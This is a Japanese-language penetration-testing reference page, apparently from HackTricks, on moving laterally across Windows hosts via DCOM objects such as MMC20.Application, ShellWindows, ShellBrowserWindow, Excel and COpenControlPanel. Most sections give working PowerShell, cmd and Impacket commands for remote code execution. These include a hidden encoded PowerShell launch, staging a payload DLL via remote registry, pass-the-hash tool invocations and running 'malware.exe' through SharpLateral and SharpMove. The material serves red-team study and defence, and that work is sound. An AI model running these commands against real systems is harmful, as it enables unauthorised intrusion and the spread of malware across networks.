# DCOM Exec

{{#include ../../banners/hacktricks-training.md}}

DCOMによる横展開が魅力的なのは、サービスやスケジュールタスクを作成する代わりに、RPC/DCOM経由で公開されている既存のCOMサーバーを再利用できるためです。実際には、最初の接続は通常TCP/135で開始され、その後、動的に割り当てられた高位のRPCポートに移行します。

## <span class="translation-source-anchor" id="prerequisites--gotchas"></span>前提条件と注意点

- 通常、ターゲット上でローカル管理者の権限が必要です。また、リモートCOMサーバーがリモートからの起動／アクティブ化を許可している必要があります。
- **2023年3月14日**以降、Microsoftはサポート対象システムに対してDCOMの強化を適用しています。低いアクティベーション認証レベルを要求する古いクライアントは、少なくとも`RPC_C_AUTHN_LEVEL_PKT_INTEGRITY`でネゴシエートしないと失敗することがあります。最新のWindowsクライアントでは通常、自動的に認証レベルが引き上げられるため、現在のツールは通常そのまま動作します。<sup>[[3]](#references)</sup>
- 手動またはスクリプトによるDCOM実行では、通常、TCP/135に加えてターゲットの動的RPCポート範囲へのアクセスが必要です。Impacketの`dcomexec.py`を使用してコマンドの出力を取得する場合は、通常、SMB経由で`ADMIN$`（または、読み書き可能な別の共有）にもアクセスできる必要があります。
- RPC/DCOMが機能していてもSMBがブロックされている場合は、`dcomexec.py -nooutput`を使ったブラインド実行が役立つことがあります。

簡単な確認：

```bash
# Enumerate registered DCOM applications
Get-CimInstance Win32_DCOMApplication | Select-Object AppID, Name

# Useful to inspect firewall/RPC issues
Test-NetConnection -ComputerName 10.10.10.10 -Port 135
```

## MMC20.Application

この手法の詳細については、[MMC20.Applicationに関する元の記事](https://enigma0x3.net/2017/01/05/lateral-movement-using-the-mmc20-application-com-object/)を確認してください。<sup>[[1]](#references)</sup>

分散コンポーネントオブジェクトモデル（DCOM）オブジェクトは、ネットワーク経由でオブジェクトとやり取りするための興味深い機能を提供します。Microsoftは、DCOMとコンポーネントオブジェクトモデル（COM）の両方について包括的なドキュメントを提供しており、[DCOMについてはこちら](https://msdn.microsoft.com/en-us/library/cc226801.aspx)、[COMについてはこちら](<https://msdn.microsoft.com/en-us/library/windows/desktop/ms694363(v=vs.85).aspx>)から参照できます。PowerShellコマンドを使用して、DCOMアプリケーションの一覧を取得できます。

```bash
Get-CimInstance Win32_DCOMApplication
```

COMオブジェクトの[MMC Application Class（MMC20.Application）](https://technet.microsoft.com/en-us/library/cc181199.aspx)を使うと、MMCスナップインの操作をスクリプトで実行できます。特に、このオブジェクトの`Document.ActiveView`には`ExecuteShellCommand`メソッドが含まれています。このメソッドの詳細は[こちら](<https://msdn.microsoft.com/en-us/library/aa815396(v=vs.85).aspx>)で確認できます。実行して確認してください。<sup>[[6]](#references)</sup>

この機能を使うと、DCOMアプリケーションを介してネットワーク経由でコマンドを実行できます。管理者としてリモートからDCOMを操作するには、次のようにPowerShellを使用できます。

```bash
[activator]::CreateInstance([type]::GetTypeFromProgID("<DCOM_ProgID>", "<IP_Address>"))
```

このコマンドはDCOMアプリケーションに接続し、COMオブジェクトのインスタンスを返します。次に、ExecuteShellCommandメソッドを呼び出して、リモートホスト上でプロセスを実行できます。処理は次の手順で行われます。

メソッドを確認する:

```bash
$com = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application", "10.10.10.10"))
$com.Document.ActiveView | Get-Member
```

RCEを取得する:

```bash
$com = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application", "10.10.10.10"))
$com.Document.ActiveView.ExecuteShellCommand(
    "cmd.exe",
    $null,
    "/c powershell -NoP -W Hidden -Enc <B64>",
    "7"
)
```

最後の引数はウィンドウスタイルです。`7`を指定すると、ウィンドウは最小化された状態になります。運用上、MMCベースの実行では通常、リモートの`mmc.exe`プロセスがペイロードを起動します。これは、以下に示すExplorerベースのオブジェクトとは異なります。

## <span class="translation-source-anchor" id="shellwindows--shellbrowserwindow"></span>ShellWindowsとShellBrowserWindow

**この手法の詳細については、元の投稿をご覧ください [https://enigma0x3.net/2017/01/23/lateral-movement-via-dcom-round-2/](https://enigma0x3.net/2017/01/23/lateral-movement-via-dcom-round-2/)**<sup>[[2]](#references)</sup>

**MMC20.Application** オブジェクトには、アプリケーション固有の `LaunchPermission` 値が設定されていないことが確認されました。<sup>[[2]](#references)</sup> これだけでアクセスが許可されるわけではありません。COM は、該当する場合、マシンの `DefaultLaunchPermission` ACL と、マシン全体に適用される起動／アクセス制限を確認します。<sup>[[9]](#references)[[10]](#references)</sup> 詳細については、[こちら](https://twitter.com/tiraniddo/status/817532039771525120)のスレッドを参照できます。また、明示的な Launch Permission が設定されていないオブジェクトをフィルタリングするには、[@tiraniddo](https://twitter.com/tiraniddo) の OleView .NET の使用が推奨されます。

特定の2つのオブジェクト、`ShellBrowserWindow` と `ShellWindows` は、明示的な Launch Permissions がないため注目されました。<sup>[[2]](#references)</sup> `HKCR:\AppID\{guid}` の下に `LaunchPermission` 値が存在しない場合、アプリケーション固有の起動 ACL がないことを意味します。リモートでのアクティブ化が制限なく許可されているという意味では**ありません**。<sup>[[9]](#references)[[10]](#references)</sup>

`MMC20.Application` と比べると、これらのオブジェクトは OPSEC の観点で目立ちにくいことがよくあります。リモートホストでは、コマンドの実行プロセスが通常 `mmc.exe` ではなく `explorer.exe` の子プロセスになるためです。

### ShellWindows

ProgID のない `ShellWindows` では、.NET の `Type.GetTypeFromCLSID` および `Activator.CreateInstance` メソッドを使用して、CLSID からオブジェクトをインスタンス化できます。この手順では、OleView .NET を使って `ShellWindows` の CLSID を取得します。インスタンス化した後は、`WindowsShell.Item` メソッドを介して操作でき、`Document.Application.ShellExecute` のようなメソッドを呼び出せます。<sup>[[2]](#references)</sup>

オブジェクトをインスタンス化してリモートでコマンドを実行する PowerShell コマンドの例を以下に示します。

```bash
# Example
$com = [Type]::GetTypeFromCLSID("<clsid>", "<IP>")
$obj = [System.Activator]::CreateInstance($com)
$item = $obj.Item()
$item.Document.Application.ShellExecute("cmd.exe", "/c calc.exe", "c:\windows\system32", $null, 0)
```

### ShellBrowserWindow

`ShellBrowserWindow` も同様ですが、CLSID を使って直接インスタンス化し、`Document.Application.ShellExecute` を呼び出せます。

```bash
$com = [Type]::GetTypeFromCLSID("C08AFD90-F2A1-11D1-8455-00A0C91F3880", "10.10.10.10")
$obj = [System.Activator]::CreateInstance($com)
$obj.Document.Application.ShellExecute(
    "cmd.exe",
    "/c whoami > C:\\Windows\\Temp\\dcom.txt",
    "C:\\Windows\\System32",
    $null,
    0
)
```

### <span class="translation-source-anchor" id="lateral-movement-with-excel-dcom-objects"></span>Excel DCOM オブジェクトを利用したラテラルムーブメント

Excel の DCOM オブジェクトを悪用することで、ラテラルムーブメントを実行できます。詳しくは、DCOM 経由のラテラルムーブメントに Excel DDE を活用する方法について、[Cybereason のブログ](https://www.cybereason.com/blog/leveraging-excel-dde-for-lateral-movement-via-dcom)での解説を読むことをおすすめします。<sup>[[5]](#references)</sup>

Empire プロジェクトには、DCOM オブジェクトを操作して Excel をリモートコード実行（RCE）に利用する方法を示した PowerShell スクリプトがあります。Excel を悪用して RCE を実現するさまざまな方法を紹介する、[Empire の GitHub リポジトリ](https://github.com/EmpireProject/Empire/blob/master/data/module_source/lateral_movement/Invoke-DCOM.ps1)にあるスクリプトの抜粋を以下に示します。

```bash
# Detection of Office version
elseif ($Method -Match "DetectOffice") {
    $Com = [Type]::GetTypeFromProgID("Excel.Application","$ComputerName")
    $Obj = [System.Activator]::CreateInstance($Com)
    $isx64 = [boolean]$obj.Application.ProductCode[21]
    Write-Host  $(If ($isx64) {"Office x64 detected"} Else {"Office x86 detected"})
}
# Registration of an XLL
elseif ($Method -Match "RegisterXLL") {
    $Com = [Type]::GetTypeFromProgID("Excel.Application","$ComputerName")
    $Obj = [System.Activator]::CreateInstance($Com)
    $obj.Application.RegisterXLL("$DllPath")
}
# Execution of a command via Excel DDE
elseif ($Method -Match "ExcelDDE") {
    $Com = [Type]::GetTypeFromProgID("Excel.Application","$ComputerName")
    $Obj = [System.Activator]::CreateInstance($Com)
    $Obj.DisplayAlerts = $false
    $Obj.DDEInitiate("cmd", "/c $Command")
}
```

最近の研究では、`Excel.Application` の `ActivateMicrosoftApp()` メソッドを使った手法も紹介されています。重要なポイントは、Excel がシステムの `PATH` を検索し、FoxPro、Schedule Plus、Project などの旧式の Microsoft アプリケーションを起動しようとすることです。攻撃者が、対象の `PATH` に含まれる書き込み可能な場所に、想定される名前のペイロードを配置できれば、Excel がそれを実行します。<sup>[[4]](#references)</sup>

この手法に必要な条件：

- 対象ホストのローカル管理者権限
- 対象に Excel がインストールされていること
- 対象の書き込み可能なディレクトリにペイロードを書き込めること（`PATH` 内）

FoxPro の検索機能（`FOXPROW.exe`）を悪用する実践例：

```bash
copy C:\Windows\System32\calc.exe \\192.168.52.100\c$\Users\victim\AppData\Local\Microsoft\WindowsApps\FOXPROW.exe
$com = [System.Activator]::CreateInstance([type]::GetTypeFromProgID("Excel.Application", "192.168.52.100"))
$com.ActivateMicrosoftApp("5")
```

攻撃元ホストでローカルの `Excel.Application` ProgID が登録されていない場合は、代わりに CLSID を使ってリモートオブジェクトをインスタンス化します：

```bash
$com = [System.Activator]::CreateInstance([type]::GetTypeFromCLSID("00020812-0000-0000-C000-000000000046", "192.168.52.100"))
$com.Application.ActivateMicrosoftApp("5")
```

実際に悪用された事例がある値：

- `5` -> `FOXPROW.exe`
- `6` -> `WINPROJ.exe`
- `7` -> `SCHDPLUS.exe`

### <span class="translation-source-anchor" id="copencontrolpanel--loading-a-registered-control-panel-dll"></span>COpenControlPanel — 登録済みのコントロール パネル DLL の読み込み

`COpenControlPanel` クラス（CLSID `{06622D85-6856-4460-8DE1-A81921B41C4B}`）は、`IOpenControlPanel`（IID `{D11AD862-66DE-4DF4-BF6C-1F5621996AF1}`）を公開します。その `Open()` メソッドにより、`Control Panel\Cpls` キーに登録されたコントロール パネル DLL が、リモートの `dllhost.exe` によって読み込まれます。テストしたシステムでは、このクラスに明示的な起動／アクセス許可がないため、既定の DCOM ポリシーが適用されます（通常、リモートでのアクティブ化には管理者権限が必要です）。ランダムな項目名を指定するだけで、`Open()` に登録済み DLL を処理させることができます。ペイロードに `.cpl` 拡張子は不要ですが、正しいアーキテクチャの有効な DLL である必要があります。<sup>[[7]](#references)</sup>

この手法は**ステージングしてトリガーする**ものであり、コマンドだけで実行するものではありません。まず DLL を対象にコピーし、それを指す `REG_EXPAND_SZ` 値を作成してから、DCOM 経由でオブジェクトをアクティブ化します。たとえば、管理者権限の Windows コンテキストから：<sup>[[7]](#references)</sup>

```cmd
copy payload.dll \\target\C$\Windows\Temp\panel.dll
reg.exe add "\\target\HKLM\Software\Microsoft\Windows\CurrentVersion\Control Panel\Cpls" /v Updater /t REG_EXPAND_SZ /d "C:\Windows\Temp\panel.dll" /f
```

公開されている [CPLDCOMTrigger](https://github.com/klsecservices/CPLDCOMTrigger) クライアントは、Impacket を使って非公開の DCOM 呼び出しを実装します。任意のコントロール パネル項目名を指定すれば十分です。`dllhost.exe` が DLL を読み込んでいても、クライアントが RPC エラーを報告する場合があります。<sup>[[8]](#references)</sup>

```bash
git clone https://github.com/klsecservices/CPLDCOMTrigger
cd CPLDCOMTrigger
python3 CPLTrig.py 'DOMAIN/user:password@target' -cpl random

# Pass-the-hash and Kerberos are also implemented
python3 CPLTrig.py 'DOMAIN/user@target' -hashes ':NTHASH' -cpl random
python3 CPLTrig.py 'DOMAIN/user@target.domain.local' -aesKey AES_KEY_HEX -dc-ip 10.10.10.10 -cpl random
```

運用面では、この手段にはファイル書き込み経路とリモート レジストリへのアクセスも必要となるため、`MMC20`/`ShellWindows` よりも痕跡が目立ちます。また、後でコントロール パネルを開くと同じエントリが再び読み込まれるため、永続化の副作用も生じます。実行後に値を削除し、予期しない `Control Panel\Cpls` の値と、`dllhost.exe` における異常な DLL 読み込みを併せて調査してください。<sup>[[7]](#references)</sup>

```cmd
reg.exe delete "\\target\HKLM\Software\Microsoft\Windows\CurrentVersion\Control Panel\Cpls" /v Updater /f
del \\target\C$\Windows\Temp\panel.dll
```

### <span class="translation-source-anchor" id="automation-tools-for-lateral-movement"></span>横展開のための自動化ツール

これらの手法を自動化するツールを 2 つ紹介します：

- **Invoke-DCOM.ps1**：Empire プロジェクトが提供する PowerShell スクリプトで、リモートマシン上でコードを実行するさまざまな方法の呼び出しを簡素化します。このスクリプトは Empire の GitHub リポジトリから入手できます。

- **SharpLateral**：コードをリモートで実行するためのツールで、次のコマンドで使用できます：

```bash
SharpLateral.exe reddcom HOSTNAME C:\Users\Administrator\Desktop\malware.exe
```

- [SharpMove](https://github.com/0xthirteen/SharpMove)：

```bash
SharpMove.exe action=dcom computername=remote.host.local command="C:\windows\temp\payload.exe\" method=ShellBrowserWindow amsi=true
```

## <span class="translation-source-anchor" id="automatic-tools"></span>自動化ツール

- PowerShell スクリプト [**Invoke-DCOM.ps1**](https://github.com/EmpireProject/Empire/blob/master/data/module_source/lateral_movement/Invoke-DCOM.ps1) を使うと、他のマシンでコードを実行するために説明したすべての方法を簡単に呼び出せます。
- Impacket の `dcomexec.py` を使うと、DCOM 経由でリモート システム上のコマンドを実行できます。現在のビルドは `ShellWindows`、`ShellBrowserWindow`、`MMC20` をサポートしており、既定では `ShellWindows` を使用します。

```bash
dcomexec.py 'DOMAIN'/'USER':'PASSWORD'@'target_ip' "cmd.exe /c whoami"

# Pick the object explicitly
dcomexec.py -object MMC20 'DOMAIN'/'USER':'PASSWORD'@'target_ip' "cmd.exe /c whoami"

# Blind execution when SMB/output retrieval is not available
dcomexec.py -object ShellBrowserWindow -nooutput 'DOMAIN'/'USER':'PASSWORD'@'target_ip' "cmd.exe /c calc.exe"
```

- [**SharpLateral**](https://github.com/mertdas/SharpLateral) も使用できます：

```bash
SharpLateral.exe reddcom HOSTNAME C:\Users\Administrator\Desktop\malware.exe
```

- [**SharpMove**](https://github.com/0xthirteen/SharpMove)も使用できます

```bash
SharpMove.exe action=dcom computername=remote.host.local command="C:\windows\temp\payload.exe\" method=ShellBrowserWindow amsi=true
```





## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [MMC20.Application COM オブジェクトを使用した横方向の移動](https://enigma0x3.net/2017/01/05/lateral-movement-using-the-mmc20-application-com-object/)
- [2] [DCOM による横方向の移動：第2ラウンド](https://enigma0x3.net/2017/01/23/lateral-movement-via-dcom-round-2/)
- [3] [KB5004442—Windows DCOM Server のセキュリティ機能バイパスに関する変更の管理（CVE-2021-26414）](https://support.microsoft.com/en-us/topic/kb5004442-manage-changes-for-windows-dcom-server-security-feature-bypass-cve-2021-26414-f1400b52-c141-43d2-941e-37ed901c769c)
- [4] [横方向の移動：DCOM Excel Application の機能を悪用する](https://specterops.io/blog/2023/10/30/lateral-movement-abuse-the-power-of-dcom-excel-application/)
- [5] [DCOM 経由の横方向の移動に Excel DDE を活用する](https://www.cybereason.com/blog/leveraging-excel-dde-for-lateral-movement-via-dcom)
- [6] [technet.microsoft.com - MMC アプリケーション クラス (MMC20.Application)](https://technet.microsoft.com/en-us/library/cc181199.aspx)
- [7] [リモートコマンド実行に DCOM オブジェクトを使用する](https://securelist.com/lateral-movement-via-dcom-abusing-control-panel/118232/)
- [8] [CPLDCOMTrigger](https://github.com/klsecservices/CPLDCOMTrigger)
- [9] [DefaultLaunchPermission - Microsoft Learn](https://learn.microsoft.com/en-us/windows/win32/com/defaultlaunchpermission)
- [10] [MS-DCOM：付録 B、製品の動作 - Microsoft Learn](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-dcom/acc42954-4073-4f05-b850-efd562022077)
{{#include ../../banners/hacktricks-training.md}}
